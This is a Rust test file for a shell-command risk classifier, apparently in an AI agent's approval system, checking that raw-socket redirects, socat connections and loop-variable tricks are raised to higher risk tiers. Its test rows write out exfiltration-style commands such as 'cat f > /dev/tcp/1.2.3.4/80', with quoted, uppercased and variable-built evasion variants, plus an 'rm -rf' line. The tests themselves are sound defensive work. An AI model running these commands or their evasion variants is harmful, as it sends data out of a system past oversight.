//! PR 0 of the approval-friction spec (2026-12-15, §4.7 and §7): three raises.
//!
//! `today` is a row's tier before PR 0, as measured; `after` is the tier the
//! spec's table wants. A row expects `after` once its rule is in `LANDED`,
//! `today` before that. No row may go below `today`.

use super::*;

/// Which PR 0 rule a row is about.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Rule {
    /// R2e: a line that may open a raw socket.
    Socket,
    /// `socat` joins the egress heads.
    Socat,
    /// R2f: a `for` loop name must be lowercase, like an assignment.
    LoopName,
    /// A row PR 0 must not change.
    Kept,
}

struct Row {
    cmd: &'static str,
    rule: Rule,
    today: RiskTier,
    after: RiskTier,
}

const fn row(cmd: &'static str, rule: Rule, today: RiskTier, after: RiskTier) -> Row {
    Row {
        cmd,
        rule,
        today,
        after,
    }
}

/// The rules already in the code. Each raise task adds its own, in the same
/// commit as the rule.
const LANDED: &[Rule] = &[Rule::Socket, Rule::Socat, Rule::LoopName];

fn expected(r: &Row) -> RiskTier {
    if LANDED.contains(&r.rule) {
        r.after
    } else {
        r.today
    }
}

const ROWS: &[Row] = &[
    row(
        "cat f > /dev/tcp/1.2.3.4/80",
        Rule::Socket,
        RiskTier::Write,
        RiskTier::NetworkEgress,
    ),
    row(
        "cat f > /dev/udp/1.2.3.4/53",
        Rule::Socket,
        RiskTier::Write,
        RiskTier::NetworkEgress,
    ),
    row(
        "exec 3<>/dev/tcp/h/80",
        Rule::Socket,
        RiskTier::Write,
        RiskTier::NetworkEgress,
    ),
    row(
        "cat f &>/dev/tcp/h/80",
        Rule::Socket,
        RiskTier::Write,
        RiskTier::NetworkEgress,
    ),
    row(
        "cat f 2>/dev/tcp/h/80",
        Rule::Socket,
        RiskTier::Write,
        RiskTier::NetworkEgress,
    ),
    row(
        "cat f >>/dev/tcp/h/80",
        Rule::Socket,
        RiskTier::Write,
        RiskTier::NetworkEgress,
    ),
    row(
        "bash -c 'cat f > /dev/tcp/h/80'",
        Rule::Socket,
        RiskTier::Write,
        RiskTier::NetworkEgress,
    ),
    row(
        r#"cat f > "/dev/tcp/h/80""#,
        Rule::Socket,
        RiskTier::Write,
        RiskTier::NetworkEgress,
    ),
    row(
        r#"cat f > /dev/"tcp"/h/80"#,
        Rule::Socket,
        RiskTier::Write,
        RiskTier::NetworkEgress,
    ),
    row(
        "cat f > /DEV/TCP/h/80",
        Rule::Socket,
        RiskTier::Write,
        RiskTier::NetworkEgress,
    ),
    row(
        "p=tcp; cat f > /dev/$p/h/80",
        Rule::Socket,
        RiskTier::Write,
        RiskTier::NetworkEgress,
    ),
    row(
        "git status > /dev/tcp/h/80",
        Rule::Socket,
        RiskTier::Write,
        RiskTier::NetworkEgress,
    ),
    row(
        "rm -rf x > /dev/tcp/h/80",
        Rule::Kept,
        RiskTier::Destructive,
        RiskTier::Destructive,
    ),
    row(
        "socat - TCP:h:80",
        Rule::Socat,
        RiskTier::Write,
        RiskTier::NetworkEgress,
    ),
    row(
        "/usr/bin/socat - TCP:h:80",
        Rule::Socat,
        RiskTier::Write,
        RiskTier::NetworkEgress,
    ),
    row(
        "for PATH in /x; do ls; done",
        Rule::LoopName,
        RiskTier::Read,
        RiskTier::Write,
    ),
    // Measured `Write`, not `Read`: `git status` is never a proved read
    // (`ALWAYS_TOUCHES`, `bash_class/git/worktree.rs:12`, #1937), loop or no
    // loop. R2f does not move this row; the `PATH` row above is the one it does.
    row(
        "for HOME in /x; do git status; done",
        Rule::LoopName,
        RiskTier::Write,
        RiskTier::Write,
    ),
    row(
        "for p in /x; do ls; done",
        Rule::Kept,
        RiskTier::Read,
        RiskTier::Read,
    ),
    row(
        "python3 x.py > $TMPDIR/out",
        Rule::Kept,
        RiskTier::Write,
        RiskTier::Write,
    ),
    row(
        "gh issue list --limit 10 2>/dev/null",
        Rule::Kept,
        RiskTier::Read,
        RiskTier::Read,
    ),
];

fn tier(cmd: &str) -> RiskTier {
    classify("bash", Some(&serde_json::json!({ "command": cmd })))
}

#[test]
fn every_row_gives_its_expected_tier() {
    for r in ROWS {
        assert_eq!(tier(r.cmd), expected(r), "{:?} row: {}", r.rule, r.cmd);
    }
}

/// "PR 0 only raises." (§4.7)
#[test]
fn no_row_goes_below_today() {
    for r in ROWS {
        assert!(r.after >= r.today, "{:?} row lowered: {}", r.rule, r.cmd);
        assert!(
            tier(r.cmd) >= r.today,
            "{:?} row lowered: {}",
            r.rule,
            r.cmd
        );
    }
}

/// No socket line is a proved read, so no read grant (`grant_for` in
/// `mur-core/src/cmd/agent/cli/dest.rs:73`) can be minted for one.
#[test]
fn no_socket_row_is_a_proved_read() {
    for r in ROWS.iter().filter(|r| r.rule == Rule::Socket) {
        assert!(
            crate::hitl::dest::classify_bash(r.cmd).is_none(),
            "proved: {}",
            r.cmd
        );
    }
}
